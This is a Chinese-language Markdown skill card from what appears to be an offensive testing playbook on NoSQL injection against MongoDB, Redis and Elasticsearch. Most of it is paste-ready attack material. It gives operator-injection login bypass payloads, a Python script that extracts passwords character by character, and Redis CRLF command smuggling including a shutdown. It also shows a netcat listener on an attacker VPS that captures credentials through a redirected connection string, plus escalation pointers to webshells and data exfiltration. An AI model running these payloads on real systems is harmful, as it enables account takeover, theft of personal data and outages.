---
name: nosql-injection
description: >-
  JSON body 与文档库查询被污染时用这张。触发：`{"username":"x","password":"y"}` 登录、`?id[$ne]=1`
  这种数组风格参数、报错含 `MongoError` / `Cast to ObjectId failed` / `BSONTypeError` / `E11000`、
  参数被塞进 `find()`/`findOne()`/`aggregate()`、Redis 的 key 或命令由参数拼、ES `_search?q=` 可控。
  产出：操作符注入落地的原始请求（$ne/$gt/$where）+ 一条把数据真取出来的路径（正则/字典序盲注）。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - nosql 家族散卡（Mongo 操作符注入、Node/PHP 驱动类型混淆、$regex 枚举、ES query_string、Redis 拼接）
version: 1.0.0
---

# NoSQL 注入（Mongo / Redis / ES 查询面）

## 一、触发信号

- 请求体是 JSON 且字段名与库字段同名：`{"username":"a","password":"b"}`、`{"filter":{...},"limit":50}`。
- 参数以数组/对象形态出现：`?username[$ne]=x`、`?id[$gt]=0`、form body `username[$regex]=.*`（PHP `parse_str` 会把 `a[b]` 解析成数组）。
- 报错指纹：`MongoError`、`Cast to ObjectId failed for value`、`BSONTypeError`、`E11000 duplicate key error`、`MongooseError`、`pymongo.errors`、`Redis command timed out`、`unknown command`。
- 返回结构像文档库：`_id` 是 24 位 hex、字段没有固定顺序、同一接口不同记录字段数不同。
- 服务端代码形态：`User.findOne({username: req.body.username})`——把整个对象丢进查询，客户端能带操作符进来。
- 排序/投影也被透传：`{"sort":{"$natural":-1}}`、`{"projection":{"password":1}}`、`{"$where":"..."}`。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | ① 认证：操作符让条件恒真并**返回他人真实数据**（登录后 `/api/me` 里 uid 不是我们注册的那个；或列表接口返回全量）；② 盲注：`$regex`/`$gt` 能逐位推进，错字符立刻不命中，连续 3 位正确可复现；③ 时间：`$where` 忙等 5 s 三次 ≥ 基线+4.5 s，而字面量对照不延 | 接口 + 操作符 + 原始请求 + 还原出的真实值/条数 |
| `unverified` | 操作符被接受但响应无差别；只报了 `MongoError`（证明库是 Mongo，没证明可控）；`$where` 不报错也不执行 | 记"到点未打通" |
| `hint` | 数组注入 200 但结果集不变；`$ne` 被剥成空对象（写成 `{}` 后条件恒真但被服务端类型校验挡掉） | 只进台账 |
| `false-positive` | `{"$ne":null}` 与 `{"$ne":"不存在的值"}` **响应字节完全相同**（说明 body 被当字符串处理，没进查询）；登录成功但那是演示账号/免密；`*` 通配来自 SQL `LIKE` | 记排除原因 |

关键鉴别：**恒真不等于注入**。只有"操作符版本有数据、字面量版本没数据"才叫注入；两者一致就是被字符串化了。

## 三、可直接粘贴的命令

### 3.0 基线（三次取样，看状态码 + 字节数 + 业务码）

```bash
for i in 1 2 3; do curl -s -m 15 -X POST '<TARGET>/api/login' -H 'Content-Type: application/json' \
  -d '{"username":"zzz_nouser","password":"zzz_nopass"}' -w '\n%{http_code} %{size_download}\n'; done
```

### 3.1 操作符注入全家（先恒真，再定位，再选人）

先定义一次发包函数，后面每行都能直接跑：

```bash
J() { curl -s -m 15 -X POST '<TARGET>/api/login' -H 'Content-Type: application/json' -d "$1" -w '\n%{http_code} %{size_download}\n'; }
```

```bash
J '{"username":{"$ne":null},"password":{"$ne":null}}'                       # $ne 恒真
J '{"username":{"$ne":"zzz_nouser"},"password":{"$ne":"zzz_nopass"}}'       # 对照组：字节数应与上面不同
J '{"username":{"$gt":""},"password":{"$gt":""}}'
J '{"username":{"$in":["admin","root","administrator"]},"password":{"$exists":true}}'
J '{"username":{"$nin":["zzz_nouser"]},"password":{"$ne":"zzz"}}'
J '{"username":{"$regex":"^admin"},"password":{"$ne":1}}'                   # 锁定具体用户
J '{"$where":"this.username==\"admin\""}'                                   # 老 mongod（4.2 起默认禁 JS，静默失效）
J '{"$where":"function(){var d=new Date();while(new Date()-d<5000){}return true}"}'   # $where 时间盲（无 sleep，用忙等）
J '{"filter":{"$expr":{"$eq":[1,1]}},"limit":100}'                          # 聚合/过滤面
J '{"filter":{"$jsonSchema":{"required":["password"]}},"limit":100}'
```

### 3.2 数组风格（PHP / form / query 三种入口）

```bash
curl -s -m 15 -X POST '<TARGET>/api/login' -d 'username[$ne]=1&password[$ne]=1'
curl -s -m 15 --get --data-urlencode 'username[$ne]=x' '<TARGET>/api/user'
curl -s -m 15 --get --data-urlencode 'username[$regex]=^admin' '<TARGET>/api/user'
curl -s -m 15 --get --data-urlencode 'id[$gt]=0' '<TARGET>/api/order'
```

### 3.3 类型混淆（同一字段既当字符串又当对象/数组）

```bash
J '{"username":"admin","password":["x"]}'                                   # 数组绕过（=== 比较时必失败但报 Cast）
J '{"username":["admin",{"$ne":null}],"password":{"$ne":null}}'             # 操作符塞进数组元素
J '{"price":{"$gt":0},"status":{"$ne":"deleted"}}'                          # 数字/布尔混淆
J '{"filter":{"$where":"1==1"},"limit":5000,"skip":0}'                      # 嵌套 key 整体拼进查询
curl -s -m 15 '<TARGET>/api/order?id=507f1f77bcf86cd799439011'              # 格式正确的 ObjectId 对照
curl -s -m 15 --get --data-urlencode 'id[$gt]=' '<TARGET>/api/order'
```

### 3.4 正则盲注（逐位还原用户名/邮箱/明文口令前缀）

```bash
cat > /tmp/nosql_regex.py <<'PY'
import requests, re, string, sys
U = "<TARGET>/api/login"; H = {"Content-Type": "application/json"}
ALPHA = string.ascii_lowercase + string.digits + "_.@-"
def hit(prefix, field="username"):
    body = {field: {"$regex": "^" + re.escape(prefix)}, "password": {"$ne": "zzz"}
            } if field == "username" else {"username": {"$regex": "^admin$"}, "password": {"$regex": "^" + re.escape(prefix)}}
    r = requests.post(U, json=body, headers=H, timeout=15)
    return r.status_code == 200 and b"token" in r.content and len(r.content) > 40
known = ""
while len(known) < 48:
    for c in ALPHA:
        if hit(known + c):
            known += c; print("=>", known, flush=True); break
    else:
        break
print("FINAL", known)
PY
python3 /tmp/nosql_regex.py
```

无 `token` 字段时把 oracle 换成字节数：`return len(r.content)`，然后比较每个字符的 `len` 是否与"命中基线"一致（连续 3 位可比即成立）。

### 3.5 字典序二分（`$regex` 被转义时的替代路径）

```bash
# 用 $lt/$gte 对字段做范围收敛，逐位还原明文（命中位确定后换双字符：$gte:"ad" & $lt:"ae"）
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z; do
  printf '%-3s ' "$c"; curl -s -o /dev/null -m 15 -w '%{size_download} %{http_code}\n' -X POST '<TARGET>/api/login' -H 'Content-Type: application/json' -d "{\"username\":\"admin\",\"password\":{\"\$gte\":\"$c\",\"\$lt\":\"$c\uffff\"}}"
done
```

### 3.6 Redis / ES 侧的拼接

```bash
# key 直接拼进 KEYS/GET：通配即枚举
curl -s -m 15 --get --data-urlencode 'key=*' '<TARGET>/api/cache/get'
curl -s -m 15 --get --data-urlencode 'key=session:*' '<TARGET>/api/cache/get'
# CRLF 拼命令（少数自研 PHP/Node 客户端会中）
curl -s -m 15 --get --data-urlencode $'key=x\r\nCONFIG GET dir\r\n' '<TARGET>/api/cache/get'
curl -s -m 15 --get --data-urlencode $'key=x\r\nSHUTDOWN NOSAVE\r\n' '<TARGET>/api/cache/ping'   # 只在演练环境试
# ES query_string 注入（能改查询逻辑即可读数）
curl -s -m 15 --get --data-urlencode 'q=(1)' '<TARGET>/_search?pretty'
curl -s -m 15 --get --data-urlencode 'q=-_exists_:password' '<TARGET>/_search?pretty'
curl -s -m 15 --get --data-urlencode 'q=*' '<TARGET>/index/_search?size=100&pretty'
# 连接串/主机可控时：把目标指向 <VPS> 的假 Mongo/假 Redis，抓它带过来的明文凭据
nc -lvvp 27017                                              # <VPS> 侧收包
curl -s -m 15 '<TARGET>/api/order?mongo=mongodb://<VPS>:27017/test'
curl -s -m 15 --get --data-urlencode 'mongo=mongodb://<COLLAB>:27017/test' '<TARGET>/api/order'   # 顺带判 DNS 出网
```

### 3.7 落库留痕

```bash
curl -s -m 15 -X POST '<TARGET>/api/login' -H 'Content-Type: application/json' -d '{"username":{"$regex":"^admin"},"password":{"$ne":1}}' -o runs/$(date +%s)-nosql-login.json -w '%{http_code} %{size_download}\n'
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 操作符登录进后台 | 后台功能面/导出 | `authz/admin-panel-gate`、`admin-export-harvest` |
| 还原出管理员密码或哈希 | 离线破解、同口令复用 | `credential-attack` |
| 全量文档（用户/PII） | 定量导出、去重、完整性 | `api-data-exfil`、`postexp/data-quality-verify` |
| Mongo 账号可写且开了 `system.js` | 服务端 JS 执行 | 本卡 §3.1 → `postexp/host-post-exploit` |
| Redis 可写配置 | 写 crontab / SSH key / WebShell | `unauth-exploit`（Redis 四路） |
| ES 未授权读全索引 | 全量 dump 与敏感字段筛 | `unauth-exploit` |

## 五、常见假阴性

1. **只看 HTTP 状态码**：很多中台返回 `200 + {"code":400}`；操作符其实已被接受，判据要落到 body 的业务码和 `token`/数据字段。
2. **只发 `$ne:null`**：部分驱动把 `null` 当"字段存在性校验"，被中间层清洗后就变成正常查询；三版都试 `{"$ne":null}` / `{"$gt":""}` / `{"$regex":".*"}` / `{"$in":[true]}`。
3. **只打 JSON**：form-encoded 里 `username[$ne]=1` 才会被 PHP 解析成数组；把 `Content-Type: application/x-www-form-urlencoded` 再打一遍。
4. **把"200 无 token"当失败**：可能是二次验证或设备指纹门，操作符已生效；与 `{"username":"zzz_nouser"}` 的响应逐字节对比。
5. **`$where` 不执行就判"没洞"**：mongod 4.2+ 默认禁 server-side JS，`$where` 静默失效；换操作符，不要下"不可注入"的结论。
6. **`$regex` 被转义**：`^a` 与 `^ad` 都恒不命中时，说明服务端做了 `escape()`；改走 §3.5 的 `$gte/$lt` 字典序。
7. **生产库上跑重度正则**：ReDoS 会让 mongod CPU 打满、整站 502，反过来把"慢"误读成"通了"；盲注一次只测一个字符并加 `--limit`。

## 六、清理与留痕

- 删除注入过程中写入/改动的测试文档（`$where` 或 update 链顺带改过数据时，先备份 `_id` 列表再回滚）。
- Redis：`DEL` 测试 key；`CONFIG GET dir` 之后如果改过 `dir`/`dbfilename`，全部还原并 `CONFIG REWRITE`。
- ES：不要把 `index/_delete_by_query` 用在真实数据上；测试只读。
- 留痕 `runs/<ts>-nosql-<host>.md`：接口、操作符原文、恒真版与字面量版的 `size_download` 对照、还原出的真实值、`$where` 忙等的三次耗时。

## 七、与相邻卡的分工

关系型 SQL 走 `sqli`；Mongo/Redis/ES 的**查询条件注入**由本卡负责；Redis/ES 的**未授权访问**（无凭据直接连）走 `unauth-exploit`；GraphQL 字段与文档枚举走 `api-docs-delta`；前端原型链污染导致的查询污染走 `prototype-pollution`。
